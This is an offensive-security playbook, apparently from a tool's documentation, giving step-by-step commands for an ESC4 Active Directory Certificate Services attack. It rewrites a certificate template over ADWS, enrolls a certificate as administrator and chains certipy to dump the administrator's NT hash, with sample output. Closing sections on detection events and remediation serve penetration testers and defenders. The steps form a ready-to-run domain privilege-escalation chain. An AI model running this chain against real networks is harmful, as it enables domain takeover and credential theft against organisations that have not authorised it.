# Playbook — ESC4 via Full SOAP

ESC4 abuses an over-permissive DACL on a certificate template object. Any principal with `WriteProperty` on the template can flip two attributes (`msPKI-Certificate-Name-Flag`, `msPKI-Enrollment-Flag`) to turn the template into an ESC1 (enrollee-supplied SAN with Client Authentication EKU). The resulting ESC1 lets the attacker enroll under any UPN — including `administrator@<domain>`.

This playbook assumes the only exposed Microsoft ports from the attacker's Linux host are `tcp/9389` (ADWS) on the DC and `tcp/443` (HTTPS) on the CA host.

## Scenario

| Field | Value |
|---|---|
| Domain | `corp.local` |
| DC | `dc01.corp.local` / `10.0.0.10` |
| CA short name | `corp-CA` |
| Attacker identity | `alice@corp.local` |
| Attacker credential | `Password123!` |
| Vulnerable template | `VulnTpl` (writeable by `alice`) |
| Target | `administrator@corp.local` |

## Prerequisite — `--cert-find` check

Enumerate templates and confirm `VulnTpl` is flagged as ESC4:

~~~bash
soaphound --cert-find \
  -u alice -p 'Password123!' \
  -d corp.local \
  -dc dc01.corp.local -dc-ip 10.0.0.10 \
  --output-dir /tmp/esc4
~~~

Look up `VulnTpl` in `/tmp/esc4/*_cert_find.txt` and confirm the finding line reports `ESC4: alice@CORP.LOCAL has WriteProperty on template`.

## Step 1 — Weaponize

The ESC4-to-ESC1 flip is a single `writeProperty` on the template object. Soaphound.py does not ship an attribute writer today; the step currently rides [SOAPy](https://github.com/logangoins/SOAPy)'s `--set-attribute` primitive, which uses the same ADWS transport Soaphound.py uses for reads.

~~~bash
SOAPy -u alice -p 'Password123!' -d corp.local \
      --dc dc01.corp.local \
      --set-attribute 'CN=VulnTpl,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=corp,DC=local' \
      msPKI-Certificate-Name-Flag '0x1'
~~~

Setting the `ENROLLEE_SUPPLIES_SUBJECT` bit (`0x1`) is the ESC4-to-ESC1 pivot. The companion attribute `msPKI-Enrollment-Flag` may need `0x0` depending on prior values — reconcile against the `--cert-find` output.

## Step 2 — Discover the CES endpoint

~~~bash
soaphound --list-policies-ws \
  -u alice -p 'Password123!' \
  -d corp.local \
  -dc dc01.corp.local -dc-ip 10.0.0.10 \
  --ca corp-CA --insecure-ssl
~~~

Note the CES URL for `corp-CA` (typically `https://dc01.corp.local/corp-CA_CES_Kerberos/service.svc/CES`) and the exact case of `VulnTpl` as returned by MS-XCEP.

## Step 3 — Enroll as `administrator`

~~~bash
soaphound --enroll-ws \
  -u alice -p 'Password123!' \
  -d corp.local \
  -dc dc01.corp.local -dc-ip 10.0.0.10 \
  --ca corp-CA --template VulnTpl \
  --upn 'administrator@corp.local' \
  --out /tmp/esc4/admin.pfx \
  --insecure-ssl
~~~

MS-WSTEP `RequestSecurityToken` returns a certificate whose SAN carries `administrator@corp.local`.

## Step 4 — Chain to NT hash

With `certipy` on `PATH`, Soaphound.py chains the `certipy auth` step from the same invocation. Both PKINIT and the resulting NT hash are retrieved from the DC with the just-issued certificate:

~~~bash
soaphound --enroll-ws \
  -u alice -p 'Password123!' \
  -d corp.local \
  -dc dc01.corp.local -dc-ip 10.0.0.10 \
  --ca corp-CA --template VulnTpl \
  --upn 'administrator@corp.local' \
  --out /tmp/esc4/admin.pfx \
  --auth-dc 10.0.0.10 \
  --insecure-ssl
~~~

Expected tail (abbreviated):

~~~
[*] Certificate issued and written to /tmp/esc4/admin.pfx
[*] Chaining certipy auth → 10.0.0.10
[certipy] Using principal: administrator@corp.local
[certipy] Trying to get TGT ...
[certipy] Got TGT
[certipy] NT hash for 'administrator': aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0
~~~

## Full one-liner

Weaponize separately (Step 1), then run the chained one-liner:

~~~bash
soaphound --enroll-ws \
  -u alice -p 'Password123!' \
  -d corp.local -dc dc01.corp.local -dc-ip 10.0.0.10 \
  --ca corp-CA --template VulnTpl \
  --upn 'administrator@corp.local' --out /tmp/esc4/admin.pfx \
  --auth-dc 10.0.0.10 --insecure-ssl
~~~

## Detection footprint

| Event | Where | When |
|---|---|---|
| `5136`/`5137` | DC Security | Step 1 — attribute change on the template object. Requires a per-object SACL on the template plus the "Directory Service Changes" Advanced Audit subcategory. |
| `5156` | DC WFP | Every step — ADWS and HTTPS connections, if WFP connection auditing is on. |
| `4886` | CA Security | Step 3 — certificate request received. |
| `4887` | CA Security | Step 3 — certificate request approved and issued. |
| `4899` | CA Security | Step 3 — certificate request handled by the policy module. |
| `4768` | DC Security | Step 4 — Kerberos TGT request with pre-auth type `16` (PKINIT). |

The `4768` with Pre-Auth Type `16` is the strongest post-hoc signal of a certificate-based primary logon.

## Remediation

- Audit DACLs on every certificate template; `WriteProperty` outside Enterprise Admins / Domain Admins is almost always a mistake.
- Enable per-template SACLs so attribute flips raise `5136`.
- Enforce EPA on `/certsrv/` and route `_CES_Kerberos` endpoints through gMSA-only identities.
- Enforce strong certificate binding (`StrongCertificateBindingEnforcement = 2`) so Weak-mapping-based variants of ESC9/ESC10 cannot be chained from the issued cert.

## References

- Certified Pre-Owned (SpecterOps): https://posts.specterops.io/certified-pre-owned-d95910965cd2
- SOAPy — `--set-attribute` primitive: https://github.com/logangoins/SOAPy
- Certipy: https://github.com/ly4k/Certipy
- MS-WCCE: https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/
